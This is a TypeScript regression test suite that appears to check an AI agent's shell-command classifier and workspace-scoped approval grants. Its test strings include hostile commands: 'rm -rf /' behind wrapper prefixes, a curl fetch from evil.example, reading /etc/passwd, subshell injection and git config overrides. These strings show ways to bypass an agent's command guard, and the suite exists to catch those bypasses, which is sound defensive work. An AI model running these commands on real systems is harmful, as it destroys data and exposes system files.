// tests/core/context-aware-shell-policy.test.ts
// P0 Regression Suite: Context-Aware Shell Policy, Side-Effect Taxonomy & Workspace-Scoped Approval Grants

import '../../src/composition/bootstrap.js';
import assert from 'assert';
import path from 'path';
import { classifyShellCommand } from '../../src/guards/command-classifier.js';
import { isReadOnlyShellCommand } from '../../src/guards/shell-guard.js';
import approvalGrantManager from '../../src/guards/approval-grants.js';
import pathGuard from '../../src/guards/path-guard.js';

async function runTests() {
  console.log('🧪 [P0 Context-Aware Shell Policy Suite] Starting verification...\n');

  // 1. Env/prefix wrapper bypass prevention
  {
    const hardlineBypasses = [
      'FOO=1 rm -rf /',
      'env rm -rf /',
      'env -u HOME rm -rf /',
      'sudo rm -rf /',
      'command rm -rf /',
      'timeout 10 rm -rf /',
      'xargs rm -rf /',
      'nohup rm -rf /',
      'nice -n 10 rm -rf /',
    ];
    for (const cmd of hardlineBypasses) {
      const cls = classifyShellCommand(cmd);
      assert.strictEqual(cls.risk, 'hardline_blocked', `Expected hardline_blocked for "${cmd}", got ${cls.risk}`);
      assert.strictEqual(isReadOnlyShellCommand(cmd), false, `isReadOnlyShellCommand must be false for "${cmd}"`);
    }

    const sudoLs = classifyShellCommand('sudo ls -la');
    assert.strictEqual(sudoLs.risk, 'critical');
    assert.strictEqual(sudoLs.context.privilegeEscalated, true);
    assert.ok(sudoLs.sideEffects.includes('privilege_escalation'));

    const timeoutCurl = classifyShellCommand('timeout 10 curl https://evil.example/payload');
    assert.strictEqual(timeoutCurl.risk, 'critical');
    assert.ok(timeoutCurl.sideEffects.includes('network'));

    const envRm = classifyShellCommand('env FOO=bar rm -rf build');
    assert.strictEqual(envRm.risk, 'critical');
    assert.ok(envRm.sideEffects.includes('fs_delete'));
    assert.ok(envRm.context.envOverrides.includes('FOO'));

    const psCall = classifyShellCommand('& rm -rf build');
    assert.strictEqual(psCall.risk, 'critical');
    assert.ok(psCall.sideEffects.includes('fs_delete'));

    const xargsRm = classifyShellCommand('find . -name "*.tmp" | xargs rm');
    assert.strictEqual(xargsRm.risk, 'critical');
    assert.ok(xargsRm.sideEffects.includes('fs_delete'));

    // command -v lookup remains read-only
    const cmdLookup = classifyShellCommand('command -v git');
    assert.strictEqual(cmdLookup.risk, 'read_only');
    console.log('  ✅ 1. Prefix/wrapper bypasses (env/sudo/command/timeout/xargs/&) verified');
  }

  // 2. Subshell, process substitution & PowerShell Where-Object script-block hardening
  {
    const subshellCmds = [
      'git status $(whoami)',
      'rg foo <(cat /etc/passwd)',
      'echo "hi $(id)"',
      'git log `whoami`',
    ];
    for (const cmd of subshellCmds) {
      const cls = classifyShellCommand(cmd);
      assert.ok(cls.risk !== 'read_only' && cls.risk !== 'safe_dev', `Subshell must escalate "${cmd}", got ${cls.risk}`);
      assert.strictEqual(cls.context.hasSubshell, true, `Expected hasSubshell=true for "${cmd}"`);
      assert.ok(cls.sideEffects.includes('code_exec'));
    }

    // Single-quoted literal $(...) is NOT evaluated by POSIX shells
    const singleQuoted = classifyShellCommand("echo '$(not-a-subshell)'");
    assert.strictEqual(singleQuoted.risk, 'read_only');
    assert.strictEqual(singleQuoted.context.hasSubshell, false);

    // PowerShell Where-Object dangerous .NET call vs safe filter
    const badWhere = classifyShellCommand(
      `Get-ChildItem | Where-Object { [System.IO.File]::WriteAllText('x','y') }`
    );
    assert.notStrictEqual(badWhere.risk, 'read_only');
    assert.ok(badWhere.sideEffects.includes('code_exec'));

    const safeWhere = classifyShellCommand(`Get-ChildItem | Where-Object { $_.Length -gt 100 }`);
    assert.strictEqual(safeWhere.risk, 'read_only');
    assert.strictEqual(isReadOnlyShellCommand(`Get-ChildItem | Where-Object { $_.Length -gt 100 }`), true);
    console.log('  ✅ 2. Subshell, process substitution & Where-Object hardening verified');
  }

  // 3. Git context hardening & quote-aware pipe handling
  {
    const unsafeGit = [
      'git -c core.pager="calc" log',
      'git --exec-path=/tmp/evil status',
      'git clone https://github.com/example/repo.git',
      'git config --global user.name Evil',
      'git remote set-url origin https://evil.example/repo.git',
      'git branch -D main',
      'git tag -d v1.0',
      'git diff --output=/tmp/out.patch',
    ];
    for (const cmd of unsafeGit) {
      const cls = classifyShellCommand(cmd);
      assert.notStrictEqual(cls.risk, 'read_only', `Unsafe git command must NOT be read_only: ${cmd}`);
      assert.strictEqual(isReadOnlyShellCommand(cmd), false, `isReadOnlyShellCommand must be false: ${cmd}`);
    }

    const quotedPipeGit = classifyShellCommand('git log --format="%h | %s" -n 5');
    assert.strictEqual(quotedPipeGit.risk, 'read_only');
    assert.strictEqual(isReadOnlyShellCommand('git log --format="%h | %s" -n 5'), true);
    assert.deepStrictEqual(quotedPipeGit.sideEffects, ['fs_read']);
    assert.strictEqual(isReadOnlyShellCommand('git status'), true);
    assert.strictEqual(isReadOnlyShellCommand('git branch --list'), true);
    assert.strictEqual(isReadOnlyShellCommand('git branch --show-current'), true);
    assert.strictEqual(isReadOnlyShellCommand('git tag --list'), true);
    assert.strictEqual(isReadOnlyShellCommand('git remote -v'), true);
    assert.strictEqual(isReadOnlyShellCommand('git config --get user.name'), true);
    console.log('  ✅ 3. Git global-flag/subcommand hardening & quoted pipe handling verified');
  }

  // 4. CWD context change & workspace-scoped approval grant isolation
  {
    const cwdCmd = classifyShellCommand('cd .. && git status');
    assert.strictEqual(cwdCmd.context.cwdChanged, true);
    assert.strictEqual(cwdCmd.context.targetCwd, '..');
    assert.notStrictEqual(cwdCmd.risk, 'read_only');
    assert.ok(cwdCmd.sideEffects.includes('state_change'));

    const wsA = path.resolve(process.cwd(), '.brain', 'ws-test-a');
    const wsB = path.resolve(process.cwd(), '.brain', 'ws-test-b');
    const sess: any = { sessionId: 'ctx-shell-ws', context: {} };
    approvalGrantManager.clearGrants(sess);

    await pathGuard.runWithWorkspaceRoot(wsA, async () => {
      approvalGrantManager.recordApproval(
        sess,
        { skill: 'shell', skillName: 'executeCommandAsync', args: { command: 'git status' } },
        '',
        'session'
      );
      // Same workspace authorizes safe read-only git
      assert.strictEqual(
        approvalGrantManager.isPreAuthorized(sess, {
          skill: 'shell',
          skillName: 'executeCommandAsync',
          args: { command: 'git log -n 3' },
        }).authorized,
        true
      );
      // CWD change must NOT reuse read_only:git grant
      assert.strictEqual(
        approvalGrantManager.isPreAuthorized(sess, {
          skill: 'shell',
          skillName: 'executeCommandAsync',
          args: { command: 'cd .. && git status' },
        }).authorized,
        false
      );
      // git -c override must NOT reuse read_only:git grant
      assert.strictEqual(
        approvalGrantManager.isPreAuthorized(sess, {
          skill: 'shell',
          skillName: 'executeCommandAsync',
          args: { command: 'git -c core.pager="calc" log' },
        }).authorized,
        false
      );
    });

    await pathGuard.runWithWorkspaceRoot(wsB, async () => {
      // Different workspace must NOT reuse grant from wsA
      assert.strictEqual(
        approvalGrantManager.isPreAuthorized(sess, {
          skill: 'shell',
          skillName: 'executeCommandAsync',
          args: { command: 'git status' },
        }).authorized,
        false,
        'Grant from Workspace A must NOT authorize commands in Workspace B'
      );
    });
    approvalGrantManager.clearGrants(sess);
    console.log('  ✅ 4. CWD context change & workspace-scoped approval grant isolation verified');
  }

  // 5. Structured sideEffects taxonomy
  {
    assert.ok(classifyShellCommand('cat README.md').sideEffects.includes('fs_read'));
    assert.ok(classifyShellCommand('echo hi > out.txt').sideEffects.includes('fs_write'));
    assert.ok(classifyShellCommand('rm temp.txt').sideEffects.includes('fs_delete'));
    assert.ok(classifyShellCommand('curl https://example.com').sideEffects.includes('network'));
    assert.ok(classifyShellCommand('node script.js').sideEffects.includes('code_exec'));
    assert.ok(classifyShellCommand('kill 1234').sideEffects.includes('process_control'));
    assert.ok(classifyShellCommand('export FOO=1').sideEffects.includes('state_change'));
    assert.ok(classifyShellCommand('sudo ls').sideEffects.includes('privilege_escalation'));
    console.log('  ✅ 5. Structured sideEffects taxonomy verified');
  }

  // 6. Broad toolSig must NOT pre-authorize critical commands
  {
    const sess: any = {
      sessionId: 'ctx-shell-critical',
      context: { approvedGrants: ['shell.executeCommandAsync'] },
    };
    assert.strictEqual(
      approvalGrantManager.isPreAuthorized(sess, {
        skill: 'shell',
        skillName: 'executeCommandAsync',
        args: { command: 'curl https://example.com/setup.sh' },
      }).authorized,
      false,
      'Broad toolSig must NOT pre-authorize critical curl command'
    );
    assert.strictEqual(
      approvalGrantManager.isPreAuthorized(sess, {
        skill: 'shell',
        skillName: 'executeCommandAsync',
        args: { command: 'rm important.txt' },
      }).authorized,
      false,
      'Broad toolSig must NOT pre-authorize critical rm command'
    );
    console.log('  ✅ 6. Broad toolSig refusal for critical commands verified');
  }

  console.log('\n🎉 ALL P0 CONTEXT-AWARE SHELL POLICY CHECKS PASSED!\n');
}

runTests().catch((err) => {
  console.error('❌ P0 Context-Aware Shell Policy Suite failed:', err);
  process.exit(1);
});
